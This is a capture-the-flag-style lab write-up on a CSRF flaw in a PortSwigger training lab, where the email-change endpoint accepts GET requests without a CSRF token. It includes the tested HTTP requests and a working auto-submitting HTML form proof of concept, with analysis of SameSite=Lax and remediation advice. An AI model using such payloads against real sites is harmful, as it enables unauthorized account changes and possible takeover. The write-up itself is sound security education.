# Lab: CSRF Where Token Validation Depends on Request Method

**Difficulty:** Practitioner
**Status:** Solved
**Vulnerability:** Cross-Site Request Forgery (CSRF)
**Testing Tools:** Caido, Browser DevTools, PortSwigger Exploit Server

---

## 1. Vulnerability Overview

This lab demonstrates a CSRF vulnerability caused by inconsistent CSRF token validation across different HTTP request methods.

The application implements CSRF token validation for certain request methods, but the same sensitive action can also be executed using another method without proper token validation.

The vulnerable functionality is the email change endpoint:

```http
POST /my-account/change-email
```

The original POST request includes two parameters:

- `email`: The new email address.
- `csrf`: The CSRF token associated with the user's session.

However, testing revealed that the endpoint also accepts GET requests, even when the CSRF token is completely omitted.

As a result, an attacker can create an external webpage that automatically sends a GET request to change the email address of a logged-in victim.

**Root Cause:** CSRF protection is not consistently enforced across the HTTP methods accepted by a state-changing endpoint.

---

## 2. Request and Endpoint Analysis

After logging in with the provided credentials:

```text
Username: wiener
Password: peter
```

I navigated to the account page and intercepted the email change request.

### Original POST Request

```http
POST /my-account/change-email HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

email=test%40gmail.com&csrf=VALID_CSRF_TOKEN
```

The request contained both the email parameter and a CSRF token.

The next step was to investigate whether the endpoint accepted different HTTP methods.

### Testing GET with a CSRF Token

I changed the request method from POST to GET and moved the parameters into the URL query string.

```http
GET /my-account/change-email?email=test1%40gmail.com&csrf=VALID_CSRF_TOKEN HTTP/1.1
Host: LAB-ID.web-security-academy.net
```

**Observed Response:**

```http
HTTP/1.1 302 Found
Location: /my-account?id=wiener
Content-Length: 0
```

The application redirected to the account page.

I manually checked the account page and confirmed that the email address had changed.

### Testing GET Without a CSRF Token

Next, I removed the CSRF parameter completely.

```http
GET /my-account/change-email?email=test2%40gmail.com HTTP/1.1
Host: LAB-ID.web-security-academy.net
```

**Observed Response:**

```http
HTTP/1.1 302 Found
Location: /my-account?id=wiener
Content-Length: 0
```

The email address changed successfully again.

This confirmed that the GET request could execute the sensitive action without a CSRF token.

### Important Observation

A successful `302 Found` response alone does not prove that the state change occurred. I also manually verified the account email after each request.

The important finding was that both GET requests worked:

- GET with a valid CSRF token.
- GET without any CSRF token.

This behavior demonstrates the method-dependent CSRF validation weakness targeted by the lab.

---

## 3. Understanding the GET Request Body Issue

During testing, I also encountered an interesting difference between sending parameters in a GET request body and sending them through the URL query string.

### Incorrect GET Request

One request I tested looked like this:

```http
GET /my-account/change-email HTTP/1.1
Host: LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 24

email=test%40gmail.com
```

The application returned:

```http
HTTP/1.1 400 Bad Request
```

The response indicated that the email parameter was missing.

**Why did this happen?**

The application expected the email parameter in the URL query string, not in the request body.

### Correct GET Request

```http
GET /my-account/change-email?email=test%40gmail.com HTTP/1.1
Host: LAB-ID.web-security-academy.net
```

This request successfully changed the email address.

**Key Learning:** When testing GET-based functionality, check whether the application reads parameters from the URL query string. Do not assume that parameters placed in a GET request body will be processed.

---

## 4. Exploit Development

After confirming that the GET request worked without a CSRF token, I moved to exploit development.

I used Caido's CSRF PoC Generator to generate an HTML proof of concept.

### Working CSRF PoC

```html
<!DOCTYPE html>
<html>
<head>
    <title>CSRF PoC</title>
</head>
<body>

    <h3>Standard CSRF PoC</h3>

    <form
        action="https://0a90003f0428cd9f81154e85005c005c.web-security-academy.net/my-account/change-email"
        method="GET">

        <input
            type="hidden"
            name="email"
            value="test@gmail.com">

        <input type="submit" value="Submit request">

    </form>

    <script>
        history.pushState('', '', '/');
        document.forms[0].submit();
    </script>

</body>
</html>
```

### How the PoC Works

**1. Form action**

```html
action="https://LAB-ID.web-security-academy.net/my-account/change-email"
```

Defines the target endpoint where the request will be sent.

**2. GET method**

```html
method="GET"
```

Specifies that the form will submit a GET request.

**3. Hidden email parameter**

```html
<input type="hidden" name="email" value="test@gmail.com">
```

This supplies the new email address without requiring the victim to enter anything.

The `name` attribute is important because it defines the parameter name included in the form submission.

**4. Automatic form submission**

```javascript
document.forms[0].submit();
```

Automatically submits the first form when the page loads.

**5. History API**

```javascript
history.pushState('', '', '/');
```

Changes the visible URL path of the exploit server page to `/`.

This is not required for the CSRF attack itself. The request would still work without this statement.

### Request Generated by the Working PoC

The browser effectively generates a request similar to:

```http
GET /my-account/change-email?email=test%40gmail.com HTTP/1.1
Host: LAB-ID.web-security-academy.net
```

Notice that no CSRF token is included.

The browser can attach the victim's session cookie when the applicable cookie policy permits it.

---

## 5. An Interesting HTML Form Behavior

During testing, I initially tried another PoC that placed the email parameter directly inside the form's `action` URL.

### Failed PoC

```html
<!DOCTYPE html>
<html>
<head>
    <title>CSRF PoC</title>
</head>
<body>

    <form
        action="https://LAB-ID.web-security-academy.net/my-account/change-email?email=test2%40gmail.com"
        method="GET">

        <input type="submit" value="Submit request">

    </form>

    <script>
        history.pushState('', '', '/');
        document.forms[0].submit();
    </script>

</body>
</html>
```

I expected the browser to preserve the email parameter already present in the `action` URL.

However, the application responded that the email parameter was missing.

### Why Did It Fail?

For a GET form submission, the browser serializes the form's successful controls and uses the resulting data to construct the query component of the destination URL.

In this case:

- The form had no input with `name="email"`.
- The submit button did not contribute an email parameter.
- The serialized form data was empty.
- The existing query component in the action URL was replaced with the serialized form data.

Therefore, the browser did not send the expected email parameter.

### Correct Approach

Instead of placing the email parameter directly in the action URL, define it as a named form control:

```html
<form action="https://LAB-ID.web-security-academy.net/my-account/change-email"
      method="GET">

    <input type="hidden" name="email" value="test@gmail.com">

</form>
```

Now the browser can serialize the form field and generate the correct query string.

**Key Learning:** For GET forms, the `name` and `value` attributes of form controls determine the parameters submitted by the browser. An existing query string in the action URL should not be assumed to remain unchanged.

Reference: [MDN - HTML Form Element](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/form)

---

## 6. Understanding the SameSite=Lax Behavior

Another important concept encountered during this lab was the difference between a subresource request and a top-level navigation.

### Using an Image Tag

```html
<img src="https://LAB-ID.web-security-academy.net/my-account/change-email?email=test@gmail.com">
```

The browser automatically sends a GET request to load the image.

However, if the victim's session cookie has `SameSite=Lax`, the browser normally does not include that cookie in this cross-site image request.

This happens because image loading is a subresource request, not a top-level navigation.

### Using a GET Form

```html
<form action="https://LAB-ID.web-security-academy.net/my-account/change-email"
      method="GET">

    <input type="hidden" name="email" value="test@gmail.com">

</form>

<script>
    document.forms[0].submit();
</script>
```

This form submission triggers a top-level navigation.

With `SameSite=Lax`, the browser can include the session cookie in a cross-site top-level navigation using a safe method such as GET.

### Comparison

| Request type                             | SameSite=Lax             |
| ---------------------------------------- | ------------------------ |
| Cross-site `<img>` GET                   | Cookie normally not sent |
| Cross-site `<iframe>` GET                | Cookie normally not sent |
| Cross-site top-level GET form            | Cookie sent              |
| Cross-site top-level POST form           | Cookie normally not sent |
| Cross-site top-level GET link navigation | Cookie sent              |

Important distinctions:

- `SameSite=Lax`: Allows cookies for cross-site top-level safe-method navigations.
- `SameSite=Strict`: Does not allow cookies for cross-site navigations.
- `SameSite=None; Secure`: Allows cross-site cookie use, subject to other browser restrictions.

SameSite behavior is a browser-side defense and should not be confused with server-side CSRF token validation.

Reference: [MDN - SameSite Cookies](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie#samesitesamesite-value)

---

## 7. Attack Flow

The complete attack can be summarized as follows:

```text
Attacker creates a malicious HTML page
                |
                v
Victim visits the attacker's page
                |
                v
JavaScript automatically submits GET form
                |
                v
Browser navigates to the vulnerable endpoint
                |
                v
Browser includes the victim's session cookie
when the cookie policy permits it
                |
                v
GET request reaches the email change endpoint
                |
                v
Server processes the email parameter
without requiring a CSRF token
                |
                v
Victim's email address is changed
```

---

## 8. Impact

An attacker can potentially force an authenticated victim to change their account email address without their consent.

Possible consequences include:

- Unauthorized modification of account information.
- Loss of control over the account's registered email address.
- Potential account takeover if the application's email recovery or verification workflow allows it.

The actual impact depends on the application's account recovery and email verification mechanisms.

---

## 9. Remediation

Developers should apply consistent CSRF protection to all state-changing operations.

**1. Enforce CSRF token validation**

Every state-changing request should require a valid, unpredictable CSRF token associated with the user's session.

**2. Do not modify server-side state through GET requests**

GET requests should be read-only. Sensitive actions such as changing email addresses should use an appropriate state-changing method with CSRF protection.

**3. Enforce method restrictions**

The endpoint should reject unsupported methods rather than silently allowing an alternative method to perform the same action.

**4. Use SameSite cookies as defense-in-depth**

Configure authentication cookies with an appropriate SameSite policy. However, SameSite should not be considered a replacement for CSRF tokens.

**5. Validate request origin**

Where appropriate, validate the `Origin` header and use `Referer` as an additional defense.

---

## 10. Key Learning Points

1. CSRF protection must be enforced consistently across all accepted methods for a state-changing endpoint.

2. A POST request containing a CSRF token does not prove that the same endpoint is protected against GET-based CSRF.

3. Always test alternative HTTP methods when investigating CSRF vulnerabilities.

4. For GET requests, investigate whether parameters are expected in the URL query string or request body.

5. HTML GET forms serialize their named controls into the destination URL's query component.

6. An existing query string in a GET form's `action` URL can be replaced by the serialized form data.

7. An image request and a top-level GET form submission behave differently under `SameSite=Lax`.

8. A successful HTTP status code does not independently prove that a state-changing action occurred. Verify the application state.

9. Burp Repeater and Caido are useful for identifying server-side behavior, while a browser-based PoC is necessary to test the actual CSRF attack flow.

---

## 11. Final Takeaway

The most important lesson from this lab is that CSRF protection is not simply about implementing a token for one request.

The application must consistently protect every accepted request method capable of modifying sensitive server-side state.

In this lab, changing the request method from POST to GET allowed the email change action to execute without a CSRF token. By using an automatically submitted GET form, the behavior could be reproduced through a browser-based CSRF proof of concept.
